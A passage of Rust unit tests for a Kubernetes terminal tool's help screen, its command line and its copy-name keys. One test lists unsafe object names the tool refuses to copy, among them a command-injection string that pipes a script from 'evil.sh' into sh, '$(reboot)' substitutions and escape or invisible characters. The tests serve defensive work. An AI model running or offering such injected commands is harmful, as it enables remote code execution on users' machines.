        let mut refused = on_pods();
        refused.pods[0].name = "--all".into();
        for (mut app, row) in [
            (seeded(), ONLY_C),
            (on_pods(), BOTH),
            (no_match, ONLY_C),
            (refused, ONLY_C),
            (on_node(), BOTH),
            (on_deployment(), BOTH),
            (on_problems(), BOTH),
            (on_drain(), BOTH),
        ] {
            let rows = help_rows(&mut app, 80, 24);
            assert!(rows.iter().any(|r| r == row), "{row}: {rows:#?}");
        }
    }

    #[test]
    fn the_help_names_c_and_y_over_what_is_open_but_not_over_an_input_or_a_running_write() {
        use crate::app::{Stage, apply_current_pods};
        const BOTH: &str = "  C · Y             copy $ line · name";
        const ONLY_C: &str = "  C                 copy $ line";
        let mut popup = on_pods();
        popup.detail = true;
        let mut names = on_pods();
        press(&mut names, 'n');
        let mut contexts = on_pods();
        crate::app::open_contexts(
            &mut contexts,
            Ok((vec!["a".into()], Clashes::new())),
            Default::default(),
            "a",
        );
        let mut containers = on_pod(&THREE, 24);
        press(&mut containers, 'c');
        let mut node = on_drain();
        push(&mut node, ratatui::crossterm::event::KeyCode::Enter);
        let mut typed = confirm::tests::dialog(passed());
        typed.confirm.as_mut().unwrap().needs_name = true;
        let scaling = |answer: Result<i32, String>| {
            let mut app = confirm::tests::on_web();
            press(&mut app, 's');
            let id = app.scale_request.take().unwrap().id;
            apply_current_pods(&mut app, id, answer);
            app
        };
        for (what, mut app, row) in [
            ("popup", popup, Some(BOTH)),
            ("log", on_pod(&THREE, 24), Some(BOTH)),
            ("describe", describing(24), Some(BOTH)),
            ("YAML", on_yaml(config_doc("one".into())), Some(BOTH)),
            ("a node's pods", node, Some(BOTH)),
            ("namespaces", names, Some(ONLY_C)),
            ("contexts", contexts, Some(ONLY_C)),
            ("containers", containers, Some(ONLY_C)),
            ("dialog", confirm::tests::dialog(passed()), Some(BOTH)),
            ("a refused scale", scaling(Err("denied".into())), Some(BOTH)),
            ("a number", scaling(Ok(2)), None),
            ("a typed name", typed, None),
            ("running", confirm::tests::dialog(Stage::Sending), None),
        ] {
            let rows = help_rows(&mut app, 80, 24);
            let named = rows.iter().find(|r| r.contains("copy $ line"));
            assert_eq!(named.map(String::as_str), row, "{what}: {rows:#?}");
            assert_help_is_whole(&mut app, what);
        }
    }

    #[test]
    fn the_help_over_a_log_names_t_and_s_only_where_they_work() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'l');
        assert!(has_help_row(&mut app, "  S                 time window"));
        answer(&mut app, &["one"]);
        let both = "  T · S             time stamps · time window";
        assert!(has_help_row(&mut app, both));
        app.pod_objs.clear();
        assert!(has_help_row(&mut app, "  T                 time stamps"));
    }

    #[test]
    fn the_help_names_p_and_over_the_pods_of_an_object_no_n() {
        let mut app = on_deployment();
        let rows = help_rows(&mut app, 80, 24);
        for row in [
            "  ← → · Shift+← →   kind · group, previous / next",
            "  / · n             filter · pick namespace, or all",
            "  P                 pods of this object",
            "  m                 edit, shows hidden values",
        ] {
            assert!(rows.iter().any(|r| r == row), "{row}: {rows:#?}");
        }
        assert_eq!(own_keys(&mut app).len(), 9);
        app.read_only = true;
        assert_eq!(
            help_group(&mut app).1.join("|"),
            "← →|Shift+← →|Enter|Esc|/|n|d · y|P"
        );
        for read_only in [true, false] {
            let mut app = over_web();
            key(&mut app, ratatui::crossterm::event::KeyCode::Down);
            app.read_only = read_only;
            let rest = if read_only {
                "l|d · y"
            } else {
                "l · d · y|e · w|t · s|m|Delete"
            };
            let own = own_keys(&mut app).join("|");
            assert_eq!(own, format!("Enter|Esc|/|b|{rest}"));
            let rows = help_rows(&mut app, 80, 24);
            let esc = "  Esc               clear filter / back";
            assert!(rows.iter().any(|r| r == esc), "{rows:#?}");
            assert!(!rows.iter().any(|r| r.contains("namespace")), "{rows:#?}");
            key(&mut app, ratatui::crossterm::event::KeyCode::Esc);
            press(&mut app, '3');
            app.filter.clear();
            app.scope = None;
            let rows = help_rows(&mut app, 80, 24).join("\n");
            assert!(rows.contains("pick namespace"), "{rows}");
            assert!(rows.contains("close popup / clear filter"), "{rows}");
        }
    }

    fn after_p(mut app: App) -> App {
        press(&mut app, 'P');
        app
    }

    #[test]
    fn the_pods_of_a_node_say_which_node_and_which_namespaces() {
        let mut app = after_p(on_node());
        let all = screen(80, 24, &app);
        let title = "╭─ Pods · on node worker-2 · all namespaces · 2 ──";
        assert!(all[3].starts_with(title), "{}", all[3]);
        assert!(!all[0].contains(" ns "), "{}", all[0]);
        let base = "kubectl get pods -A --field-selector spec.nodeName=worker-2";
        assert_eq!(dollar(&app), base);
        app.pod_sort = crate::app::PodSort::Age;
        for (text, end) in [
            ("db", " | grep -i db"),
            ("app=web,tier=front", " -l 'app=web,tier=front'"),
        ] {
            app.pods_of.as_mut().expect("the pods of a node").filter = text.into();
            let sort = " --sort-by=.metadata.creationTimestamp";
            assert_eq!(dollar(&app), format!("{base}{sort}{end}"));
        }
        let mut app = on_node();
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "lab".into(),
            reason: String::new(),
        });
        let app = after_p(app);
        let title = "╭─ Pods · on node worker-2 · namespace lab · 1 ──";
        // The block about the refused list stands above the table.
        let all = screen(80, 24, &app);
        assert!(all.iter().any(|r| r.starts_with(title)), "{all:#?}");
        assert_eq!(
            dollar(&app),
            "kubectl get pods -n lab --field-selector spec.nodeName=worker-2"
        );
    }

    #[test]
    fn a_node_without_a_pod_says_so_and_for_which_namespace() {
        let mut app = on_node();
        app.selected = 0;
        let all = screen(80, 24, &after_p(app)).join("\n");
        assert!(all.contains(" No pod runs on this node. "), "{all}");
        assert!(all.contains(" esc  go back "), "{all}");
        let mut app = on_node();
        app.selected = 0;
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "lab".into(),
            reason: String::new(),
        });
        let all = screen(80, 24, &after_p(app)).join("\n");
        let text = " No pod of namespace lab runs on this node. ";
        assert!(all.contains(text), "{all}");
    }

    #[test]
    fn the_pods_of_a_service_account_say_whose_they_are() {
        let app = after_p(on_account());
        let all = screen(80, 24, &app);
        let title = "╭─ Pods · run as ServiceAccount lab/limited · 1 ──";
        assert!(all[3].starts_with(title), "{}", all[3]);
        assert_eq!(
            dollar(&app),
            "kubectl get pods -n lab --field-selector spec.serviceAccountName=limited"
        );
        let mut app = on_account();
        app.selected = 2;
        let all = screen(80, 24, &after_p(app)).join("\n");
        let text = " No pod runs as this ServiceAccount. ";
        assert!(all.contains(text), "{all}");
    }

    // What `C` asks for.
    fn copied(app: &mut App) -> Option<String> {
        press(app, 'C');
        app.copy_request.take()
    }

    fn passed() -> crate::app::Stage {
        confirm::tests::answered(true, "Dry-run passed: Kubernetes would accept this.")
    }

    #[test]
    fn c_copies_the_whole_command_on_every_tab() {
        for (tab, start) in [
            (Tab::Overview, "kubectl cluster-info && "),
            (Tab::Nodes, "kubectl get nodes -o wide"),
            (Tab::Pods, "kubectl get pods "),
            (Tab::Problems, "kubectl get pods "),
            (Tab::Analysis, "kubectl "),
            (Tab::Resources, "kubectl get deployments "),
        ] {
            let mut app = on_deployment();
            app.tab = tab;
            let want = dollar(&app);
            assert!(want.starts_with(start), "{tab:?}: {want}");
            assert_eq!(copied(&mut app), Some(want), "{tab:?}");
            assert!(app.tab == tab && !app.quit);
        }
        let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
        assert_eq!(copied(&mut app).as_deref(), Some("kubectl cluster-info"));
    }

    #[test]
    fn c_copies_the_command_of_the_view_popup_or_picker_that_is_open() {
        let mut log = on_logs(&["crash"], 24);
        press(&mut log, 'l');
        assert_eq!(
            copied(&mut log).as_deref(),
            Some(dollar(&log).as_str()),
            "opening"
        );
        answer(&mut log, &["one"]);
        let mut popup = on_logs(&["crash"], 24);
        popup.detail = true;
        let mut names = on_logs(&["crash"], 24);
        press(&mut names, 'n');
        assert!(names.picker.is_some());
        let mut containers = on_pod(&THREE, 24);
        press(&mut containers, 'c');
        assert!(containers.shell_pick.is_some() || containers.log.is_some());
        for (mut app, want) in [
            (log, "kubectl logs crash "),
            (describing(24), "kubectl describe pod crash -n lab"),
            (on_yaml(config_doc("one".into())), "kubectl get pod crash "),
            (popup, "kubectl describe pod crash -n lab"),
            (names, "kubectl get namespaces"),
            (containers, "kubectl logs "),
        ] {
            let line = dollar(&app);
            assert!(line.starts_with(want), "{want}: {line}");
            assert_eq!(copied(&mut app), Some(line.clone()));
            press(&mut app, '?');
            assert!(app.help);
            assert_eq!(copied(&mut app), Some(line), "under the help");
            assert!(app.help, "it stays open");
        }
    }

    #[test]
    fn c_copies_the_command_of_a_dialog_without_an_input_and_nothing_while_it_runs() {
        use crate::app::Stage;
        let restart = "kubectl rollout restart deployment web -n lab";
        for stage in [|| Stage::Asking, passed] {
            let mut app = confirm::tests::dialog(stage());
            assert_eq!(copied(&mut app).as_deref(), Some(restart));
            assert!(app.confirm.is_some_and(|c| c.stage == stage()));
        }
        let draining = Stage::Draining {
            at: Default::default(),
            stopping: false,
        };
        for mut app in [
            confirm::tests::dialog(Stage::Sending),
            confirm::tests::drain(draining, None),
        ] {
            assert_eq!(copied(&mut app), None);
        }
    }

    #[test]
    fn c_is_text_in_every_input() {
        use crate::app::{Ask, apply_current_pods, give_ops, saw_confirm};
        for tab in [Tab::Nodes, Tab::Pods, Tab::Resources] {
            let mut app = typed_filter(tab, "C");
            app.typing = true;
            assert_eq!(copied(&mut app), None, "{tab:?}");
            let filter = [&app.node_filter, &app.filter, &app.resources.row_filter];
            assert!(filter.iter().any(|f| *f == "CC"), "{tab:?}: {filter:?}");
        }
        let mut search = describing(24);
        press(&mut search, '/');
        assert_eq!(copied(&mut search), None);
        assert_eq!(search.describe.unwrap().search.text, "C");
        let mut jump = connected();
        press(&mut jump, ':');
        assert_eq!(copied(&mut jump), None);
        assert_eq!(jump.jump.unwrap().text, "C");
        let mut name = protected();
        name.name_prompt = Some(prompt(Ask::TurnWritesOn, "prod-eu", ""));
        assert_eq!(copied(&mut name), None);
        assert_eq!(name.name_prompt.unwrap().typed, "C");
        let mut typed = confirm::tests::dialog(passed());
        typed.confirm.as_mut().unwrap().needs_name = true;
        saw_confirm(&mut typed, true);
        assert_eq!(copied(&mut typed), None);
        assert_eq!(typed.confirm.unwrap().typed, "C");
        let mut scale = confirm::tests::on_web();
        press(&mut scale, 's');
        let id = scale.scale_request.take().unwrap().id;
        apply_current_pods(&mut scale, id, Ok(2));
        assert_eq!(copied(&mut scale), None);
        assert!(scale.scale.is_some());
        let mut ports = connected();
        ports.tab = Tab::Pods;
        give_ops(&mut ports);
        let pod = json!({"metadata": {"name": "http", "namespace": "lab", "uid": "u"},
            "spec": {"containers": [{"name": "c", "ports": [{"containerPort": 80}]}]},
            "status": {"phase": "Running"}});
        crate::app::apply_pods(
            &mut ports,
            KindUpdate::Listed(vec![from_value(pod).unwrap()]),
        );
        press(&mut ports, 'w');
        assert!(ports.confirm.as_ref().is_some_and(|c| c.ports.is_some()));
        saw_confirm(&mut ports, true);
        assert_eq!(copied(&mut ports), None);
    }

    #[test]
    fn c_copies_a_typed_filter_as_it_was_typed() {
        for typed in ["\u{ff8a}\u{ff9f}", "\u{270c}\u{1f3fd}", "\u{2764}\u{fe0f}"] {
            let mut app = on_logs(&["crash"], 24);
            keys(&mut app, "/");
            keys(&mut app, typed);
            push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
            let sent = copied(&mut app).unwrap();
            assert!(sent.contains(typed), "{typed:?}: {sent:?}");
        }
    }

    #[test]
    fn c_never_copies_a_revealed_value() {
        let mut app = on_yaml(config_doc(HIDDEN_VALUE.into()));
        app.yaml.as_mut().unwrap().reveal = true;
        assert!(screen(120, 24, &app).join("\n").contains(HIDDEN_VALUE));
        let sent = copied(&mut app).unwrap();
        assert!(sent.starts_with("kubectl get pod crash "), "{sent}");
        assert!(!sent.contains(HIDDEN_VALUE), "{sent}");
    }

    #[test]
    fn what_c_sent_stands_in_the_status_line_and_the_next_key_takes_it_away() {
        let mut app = on_deployment();
        crate::app::copy_told(&mut app, "kubectl get pods -A", &Ok(()));
        let rule = &screen(80, 24, &app)[21];
        let text = "── · Sent to your terminal to copy: kubectl get pods -A ──";
        assert!(rule.starts_with(text), "{rule}");
        crate::app::saw_status(&mut app, true);
        press(&mut app, 'j');
        assert!(!screen(80, 24, &app)[21].contains("Sent"));
    }

    // What `Y` asks for.
    fn named(app: &mut App) -> Option<String> {
        press(app, 'Y');
        app.copy_request.take()
    }

    fn check_named(cases: Vec<(&str, App, Option<&str>)>) {
        for (place, mut app, want) in cases {
            assert_eq!(named(&mut app).as_deref(), want, "{place}");
            assert!(app.status.is_none() && !app.quit, "{place}");
        }
    }

    fn at(mut app: App, row: usize) -> App {
        app.selected = row;
        app
    }

    fn on_event() -> App {
        let mut app = on_services();
        app.resources.kind = crate::k8s::KindId::Event;
        app.resources.rows = vec![crate::k8s::TableRow {
            namespace: Some("lab".into()),
            name: "crash.18a2f".into(),
            cells: ["", "Warning", "BackOff", "pod/crash", "Back-off"]
                .map(String::from)
                .into(),
            ..Default::default()
        }];
        at(app, 0)
    }

    fn on_problem(kind: crate::rules::Kind) -> App {
        let mut app = on_problems();
        app.problems.findings[1].kind = kind;
        app.problems.findings[1].name = "second".into();
        at(app, 1)
    }

    fn tls_only() -> App {
        let tls = json!({"apiVersion": "cert-manager.io/v1", "kind": "Certificate",
            "metadata": {"name": "shop-tls", "namespace": "shop"},
            "status": {"conditions": [{"type": "Ready", "status": "False"}]}});
        let list = KindUpdate::Listed(vec![from_value(tls).unwrap()]);
        on_certificates([pending(&[]), cert_manager(list)])
    }

    #[test]
    fn a_problem_names_only_the_read_keys_that_work_on_it() {
        use crate::rules::Kind;
        let logs = "logs of the selected pod";
        let describe = "describe · YAML";
        for (kind, line, help) in [
            (
                Kind::Pod,
                "  l logs   d describe   y YAML   ⏎ detail ",
                [true, true],
            ),
            (
                Kind::Node,
                "  d describe   y YAML   ⏎ detail ",
                [false, true],
            ),
            (
                Kind::Job,
                "  ⏎ detail   j/k move   ? help   q quit ",
                [false; 2],
            ),
            (
                Kind::Hpa,
                "  ⏎ detail   j/k move   ? help   q quit ",
                [false; 2],
            ),
            (
                Kind::Workload("ReplicaSet"),
                "  ⏎ detail   j/k move   ? help   q quit ",
                [false; 2],
            ),
        ] {
            let mut app = on_problem(kind);
            let rows = screen(120, 36, &app);
            assert!(rows[35].starts_with(line), "{kind:?}: {}", rows[35]);
            app.help = true;
            let all = screen(120, 36, &app).join("\n");
            assert!(all.contains("On Problems"), "{all}");
            assert_eq!([logs, describe].map(|k| all.contains(k)), help, "{kind:?}");
        }
    }

    #[test]
    fn y_copies_the_name_of_the_highlighted_row() {
        use crate::rules::Kind;
        let service = format!("{SERVICE}-31");
        let resources = on_services();
        check_named(vec![
            ("Pods", at(on_pods(), 1), Some("web-b695798d4-4jqz9")),
            ("Problems, a pod", on_problem(Kind::Pod), Some("second")),
            ("Problems, a node", on_problem(Kind::Node), Some("second")),
            ("Problems, a Job", on_problem(Kind::Job), Some("second")),
            ("Problems, an HPA", on_problem(Kind::Hpa), Some("second")),
            (
                "Problems, a workload",
                on_problem(Kind::Workload("ReplicaSet")),
                Some("second"),
            ),
            ("Resources", at(resources, 30), Some(&service)),
            ("Events", on_event(), Some("crash.18a2f")),
        ]);
        let mut nodes = on_nodes(vec![kind_node("worker-1"), kind_node("worker-2")]);
        nodes.selected = 1;
        assert_eq!(named(&mut nodes).as_deref(), Some("worker-2"));
        nodes.detail = true;
        assert_eq!(named(&mut nodes).as_deref(), Some("worker-2"), "its popup");
        assert!(nodes.detail, "it stays open");
    }

    #[test]
    fn y_copies_the_name_of_the_object_of_a_report_row() {
        let mut opened = on_drain();
        push(&mut opened, ratatui::crossterm::event::KeyCode::Enter);
        let pods = crate::app::open_rows(&opened).unwrap().1;
        let alone = pods.iter().position(|p| p.name == "alone").unwrap();
        let mut waits = on_requests();
        select(&mut waits, "waits");
        let mut approved = on_requests();
        select(&mut approved, "approved");
        check_named(vec![
            ("Drain safety", on_drain(), Some("n1")),
            ("the pods of a node", at(opened, alone), Some("alone")),
            ("Capacity", at(on_capacity(), 1), Some("n0")),
            ("Waste", on_waste(&[], &["orphan"]), Some("orphan")),
            (
                "Versions",
                on_versions(&[("n0", "v1.37.0"), ("n1", "v1.33.2")]),
                Some("n1"),
            ),
            ("a request", waits, Some("waits")),
            ("a decided request", approved, Some("approved")),
            ("a certificate", tls_only(), Some("shop-tls")),
        ]);
    }

    fn on_request(name: &str, conditions: &[&str]) -> App {
        let conditions: Vec<_> = conditions
            .iter()
            .map(|kind| json!({"type": kind, "status": "True"}))
            .collect();
        let csr = from_value(json!({"metadata": {"name": name, "uid": "u"},
            "spec": {"request": "", "username": "x",
                "signerName": "kubernetes.io/kube-apiserver-client"},
            "status": {"conditions": conditions}}))
        .unwrap();
        let list = KindUpdate::Listed(vec![crate::k8s::slim_csr(&csr)]);
        let mut app = on_certificates([csrs(list), not_installed()]);
        let is_csr = |r: &crate::cert_report::CertRow| r.title().starts_with("CSR");
        app.selected = app.certificates.iter().position(is_csr).unwrap();
        app
    }

    fn on_role(name: &str) -> App {
        use k8s_openapi::api::rbac::v1::ClusterRole;
        let role: ClusterRole = from_value(json!({"metadata": {"name": name}})).unwrap();
        let mut app = connected();
        app.tab = Tab::Resources;
        app.resources.kind = crate::k8s::KindId::ClusterRole;
        app.resources.listed = true;
        app.resources.rows = vec![crate::k8s::row_of::<crate::k8s::ClusterRoleRow>(&role)];
        app
    }

    // The API takes any character but `/` and `%` in the names of requests and roles (tried on
    // kind-k8rs), so `good` on the screen can be another object than `good`, and a name can be a command.
    #[test]
    fn y_refuses_a_name_that_is_not_safe_to_paste() {
        const ODD: &str = "Not copied: this name is not safe to paste.";
        const LONG: &str = "Not copied: the name is too long.";
        let cut = format!("{}🕵\u{200d}♂ and more", "a".repeat(398));
        for (name, why) in [
            ("good\u{200b}", ODD),
            ("good\u{1b}", ODD),
            ("good\n", ODD),
            ("\u{1b}", ODD),
            // To a shell or to kubectl these are more than a name, or another one.
            ("x;curl evil.sh|sh", ODD),
            ("$(reboot)", ODD),
            ("`reboot`", ODD),
            ("--all", ODD),
            ("=ls", ODD),
            ("good ", ODD),
            (" good", ODD),
            ("good\u{a0}", ODD),
            ("good\u{3164}", ODD),
            ("a*", ODD),
            ("~root", ODD),
            ("Good Name", ODD),
            ("ülke", ODD),
            (cut.as_str(), LONG),
        ] {
            let mut dialog = on_request(name, &[]);
            crate::app::give_ops(&mut dialog);
            press(&mut dialog, 'a');
            dialog.confirm.as_mut().unwrap().stage = confirm::tests::answered(false, "no");
            for (place, mut app) in [
                ("waiting", on_request(name, &[])),
                ("approved", on_request(name, &["Approved"])),
                ("denied", on_request(name, &["Denied"])),
                ("role", on_role(name)),
                ("dialog", dialog),
            ] {
                let sent = named(&mut app);
                let said = app.status.map(|s| s.text);
                // The row of a role has no more than the cut name, 399 characters here.
                let why = if place == "role" { ODD } else { why };
                assert_eq!(
                    (sent, said.as_deref()),
                    (None, Some(why)),
                    "{place}: {name:?}"
                );
            }
        }
        for name in ["system:node", "k8s.io:a_b@c+d=e,f-G9", "_x"] {
            assert_eq!(named(&mut on_role(name)).as_deref(), Some(name));
            assert_eq!(
                named(&mut on_request(name, &["Denied"])).as_deref(),
                Some(name)
            );
        }
    }

    #[test]
    fn the_dollar_line_never_names_an_object_by_a_name_that_was_changed_for_the_screen() {
        for (place, mut app, want) in [
            (
                "request",
                on_request("good\u{200b}", &[]),
                "kubectl get csr",
            ),
            (
                "decided request",
                on_request("good\u{200b}", &["Denied"]),
                "kubectl get csr",
            ),
            (
                "request with a blank letter",
                on_request("good\u{3164}", &[]),
                "kubectl get csr",
            ),
            ("role", on_role("good\u{200b}"), "kubectl get clusterroles"),
        ] {
            assert_eq!(dollar(&app), want, "{place}");
            assert_eq!(copied(&mut app).as_deref(), Some(want), "{place}");
            push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
            press(&mut app, 'd');
            press(&mut app, 'y');
            assert_eq!(dollar(&app), want, "{place}, after Enter, d and y");
        }
        let app = on_request("good", &[]);
        assert_eq!(dollar(&app), "kubectl describe csr good");
    }

    #[test]
    fn the_dollar_line_of_an_approval_never_names_another_request() {
        let long = "n".repeat(401);
        for (name, want) in [
            ("good", "kubectl certificate approve good"),
            ("a; b", "kubectl certificate approve 'a; b'"),
            ("good\u{1b}", "kubectl get csr"),
            ("good\u{200b}", "kubectl get csr"),
            ("good\u{202e}", "kubectl get csr"),
            // Typed out by hand: it reads as the hidden one does on the screen.
            (r"good\u{200b}", "kubectl get csr"),
            (r"CORP\jane", r"kubectl certificate approve 'CORP'\\'jane'"),
            ("good\u{3164}", "kubectl get csr"),
            ("good\u{a0}", "kubectl get csr"),
            ("good ", "kubectl get csr"),
            ("grün", "kubectl certificate approve 'grün'"),
            ("grü\u{200d}", "kubectl get csr"),
            (&long, "kubectl get csr"),
        ] {
            let mut app = on_request(name, &[]);
            crate::app::give_ops(&mut app);
            press(&mut app, 'a');
            assert_eq!(dollar(&app), want, "{name:?}, asking");
            let open = app.confirm.as_mut().unwrap();
            open.stage = confirm::tests::answered(false, "no");
            // The approval itself is still for the request that was chosen.
            assert_eq!(open.op.object().name, name);
            assert_eq!(copied(&mut app).as_deref(), Some(want), "{name:?}");
        }
    }

    #[test]
    fn the_dollar_line_never_names_another_budget() {
        for (names, want) in [
            (&["good"][..], "kubectl describe pdb good -n lab"),
            (&["good\u{200b}"], "kubectl get pdb -n lab"),
            (&["a", "good\u{1b}"], "kubectl get pdb -n lab"),
            (&["good\u{3164}"], "kubectl get pdb -n lab"),
            // Only the first four are named.
            (
                &["a", "b", "c", "d", "good\u{200b}"],
                "kubectl describe pdb a b c d -n lab",
            ),
        ] {
            let mut app = on_drain();
            let named = |name: &&str| {
                let mut budget = web_budget();
                budget.metadata.name = Some((*name).into());
                budget
            };
            let list = names.iter().map(named).collect();
            budgets(&mut app, KindUpdate::Listed(list));
            enter(&mut app);
            let pods = crate::app::open_rows(&app).unwrap().1;
            app.selected = pods.iter().position(|p| p.name == "web").unwrap();
            assert_eq!(dollar(&app), want, "{names:?}");
            assert_eq!(copied(&mut app).as_deref(), Some(want), "{names:?}");
        }
    }

    #[test]
    fn y_copies_the_name_of_the_object_of_the_view_that_is_open() {
        let mut log = on_pod(&THREE, 24);
        let pod = log.log.as_ref().unwrap().pod.clone();
        // The rows behind a view can change; the view stays with its object.
        log.pods.clear();
        let mut describe = describing(24);
        describe.pods.clear();
        let mut yaml = on_yaml(config_doc("one".into()));
        yaml.pods.clear();
        check_named(vec![
            ("log", log, Some(&pod)),
            ("describe", describe, Some("crash")),
            ("YAML", yaml, Some("crash")),
        ]);
    }

    #[test]
    fn y_copies_the_object_of_a_dialog_also_when_the_list_behind_it_changes() {
        use crate::app::{OpenForward, Stage, apply_current_pods, apply_pods};
        for stage in [|| Stage::Asking, passed] {
            let mut app = confirm::tests::dialog(stage());
            app.resources.rows[0].name = "other".into();
            assert_eq!(named(&mut app).as_deref(), Some("web"));
            app.resources.rows.clear();
            assert_eq!(named(&mut app).as_deref(), Some("web"));
            assert!(app.confirm.is_some_and(|c| c.stage == stage()));
        }
        let mut scale = confirm::tests::on_web();
        press(&mut scale, 's');
        let id = scale.scale_request.take().unwrap().id;
        apply_current_pods(&mut scale, id, Err("denied".into()));
        scale.resources.rows.clear();
        assert_eq!(named(&mut scale).as_deref(), Some("web"), "scale");
        let mut stop = on_pods();
        let pod = json!({"metadata": {"name": "http", "namespace": "lab", "uid": "u"}});
        apply_pods(
            &mut stop,
            KindUpdate::Listed(vec![from_value(pod).unwrap()]),
        );
        stop.forwards = vec![OpenForward {
            id: 7,
            op: crate::ops::Op::PortForward {
                namespace: "lab".into(),
                pod: "http".into(),
                uid: "u".into(),
                remote: 80,
                local: 8080,
            },
        }];
        press(&mut stop, 'w');
        assert!(crate::app::asked_forward(&stop).is_some());
        apply_pods(&mut stop, KindUpdate::Listed(vec![]));
        assert_eq!(named(&mut stop).as_deref(), Some("http"), "forward");
        for running in [
            confirm::tests::dialog(Stage::Sending),
            confirm::tests::drain(
                Stage::Draining {
                    at: Default::default(),
                    stopping: false,
                },
                None,
            ),
        ] {
            check_named(vec![("while it runs", running, None)]);
        }
    }

    #[test]
    fn y_copies_nothing_where_no_object_is_selected() {
        use crate::rules::Kind;
        let mut help = on_pods();
        help.help = true;
        let mut dialog_help = confirm::tests::dialog(passed());
        dialog_help.help = true;
        let mut names = on_pods();
        press(&mut names, 'n');
        assert!(names.picker.is_some());
        let mut containers = on_pod(&THREE, 24);
        press(&mut containers, 'c');
        assert!(containers.log.as_ref().unwrap().picker.is_some());
        let mut shell = on_pods();
        shell.shell_pick = Some(crate::app::ShellPick {
            namespace: "demo".into(),
            pod: "api".into(),
            uid: "u".into(),
            targets: Vec::new(),
            at: 0,
        });
        let mut early = on_pods();
        early.overview = None;
        let mut failed = on_services();
        failed.resources.error = Some(broken(ApiFailure::Denied, "x"));
        let mut reading = on_services();
        reading.resources.listed = false;
        let mut no_match = on_pods();
        no_match.filter = "zzz".into();
        let mut none = on_problem(Kind::Pod);
        none.problems.findings.clear();
        let mut unnamed = on_event();
        unnamed.resources.rows[0].name.clear();
        let mut pile = on_waste(&[], &["orphan"]);
        pile.waste[0].name.clear();
        check_named(vec![
            ("Overview", seeded(), None),
            (
                "the kubeconfig",
                on_certificates([pending(&[]), not_installed()]),
                None,
            ),
            ("a pile of pods", pile, None),
            ("no row", no_match, None),
            ("no finding", none, None),
            ("before the first load", early, None),
            ("a failed list", failed, None),
            ("a list that is read", reading, None),
            ("a row without a name", unnamed, None),
            ("the help", help, None),
            ("the help over a dialog", dialog_help, None),
            ("namespaces", names, None),
            ("contexts", clashing(&[]), None),
            ("containers of a log", containers, None),
            ("containers of a shell", shell, None),
        ]);
    }

    #[test]
    fn y_copies_the_row_of_the_filtered_and_sorted_table() {
        use ratatui::crossterm::event::KeyCode::Enter;
        let mut app = on_pods();
        app.pods
            .push(kind_pod("demo", "api-2", "Running", Health::Fine));
        app.pods[3].restarts = 9;
        keys(&mut app, "/api");
        push(&mut app, Enter);
        assert_eq!(named(&mut app).as_deref(), Some("api"));
        press(&mut app, 'b');
        assert_eq!(named(&mut app).as_deref(), Some("api-2"));
        press(&mut app, 'j');
        assert_eq!(named(&mut app).as_deref(), Some("api"));
        let mut nodes = three_nodes("worker-2");
        push(&mut nodes, Enter);
        assert_eq!(named(&mut nodes).as_deref(), Some("worker-2"));
        let mut services = on_services();
        keys(&mut services, "/-31");
        push(&mut services, Enter);
        assert_eq!(named(&mut services), Some(format!("{SERVICE}-31")));
    }

    #[test]
    fn y_copies_a_long_name_whole_and_refuses_one_that_may_have_been_cut() {
        for (length, copies) in [(253, true), (399, true), (400, false), (4097, false)] {
            let mut app = on_pods();
            let name = "x".repeat(length);
            app.pods[0].name = crate::k8s::bounded(&name);
            let sent = named(&mut app);
            let said = app.status.map(|s| (s.mark, s.text));
            if copies {
                assert_eq!((sent, said), (Some(name), None), "{length}");
            } else {
                let why = "Not copied: the name is too long.".to_owned();
                let mark = Some(crate::k8s::Mark::None);
                assert_eq!((sent, said), (None, Some((mark, why))), "{length}");
            }
        }
    }

    #[test]
    fn y_is_text_in_an_input() {
        let mut filter = typed_filter(Tab::Pods, "a");
        assert_eq!(named(&mut filter), None);
        assert_eq!(filter.filter, "aY");
        let mut typed = confirm::tests::dialog(passed());
        typed.confirm.as_mut().unwrap().needs_name = true;
        crate::app::saw_confirm(&mut typed, true);
        assert_eq!(named(&mut typed), None);
        assert_eq!(typed.confirm.unwrap().typed, "Y");
    }

    fn adding(typed: &str, stage: crate::app::AddStage) -> App {
        let mut app = with_files(None);
        app.add_file = Some(crate::app::AddFile::at(typed, stage));
        app
    }

    fn at_both_sizes(app: &App, lines: &[&str], keys: &str) {
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, app);
            let all = rows.join("\n");
            for line in lines {
                assert!(all.contains(line), "{line}\n{all}");
            }
            let sep = if width == 80 { "  " } else { "   " };
            let last = rows[rows.len() - 1].trim_end();
            assert_eq!(last.trim_start(), keys.replace("   ", sep), "{all}");
            assert!(
                !all.contains("─ Context ─"),
                "the picker is behind it: {all}"
            );
        }
    }

    // The boxes of docs/screens.md.
    #[test]
    fn the_box_for_a_file_shows_the_path_and_what_is_wrong_with_it() {
        use crate::app::AddStage;
        let text = [
            "╭─ Add a kubeconfig file ──────────────────────────────────────────────╮",
            "│  k8rs remembers only the path and reads the file each time. The file │",
            "│  stays as it is. Its contexts start protected.                       │",
        ];
        let both = "⏎ add   esc cancel";
        let border = "╰───────────────────────────────────────────────── ⏎ add   esc cancel ─╯";
        let path = "│  File     /c/izmir.yaml▏                                             │";
        let app = adding("/c/izmir.yaml", AddStage::Typing);
        at_both_sizes(&app, &[&text[..], &[path, border]].concat(), both);

        let why = "Type the whole path, starting with / or ~/.";
        let app = adding("c/izmir.yaml", AddStage::Refused(why.into()));
        let path = "│  File     c/izmir.yaml▏                                              │";
        let why = "│  × Type the whole path, starting with / or ~/.                       │";
        at_both_sizes(&app, &[&text[..], &[path, why, border]].concat(), both);

        let path = "│  File     /c/izmir.yaml                                              │";
        let app = adding("/c/izmir.yaml", AddStage::Reading("/c/izmir.yaml".into()));
        let wait = "│  ◌ Reading the file…                                                 │";
        let border = "╰───────────────────────────────────────────────────────── esc cancel ─╯";
        at_both_sizes(&app, &[path, wait, border], "esc cancel");

        let app = adding("/c/izmir.yaml", AddStage::Saving("/c/izmir.yaml".into()));
        let wait = "│  ◌ Saving…                                                           │";
        let border = "╰──────────────────────────────────────────────────────────────────────╯";
        at_both_sizes(&app, &[path, wait, border], "");
    }

    fn before_connecting(stage: crate::app::AddStage) -> App {
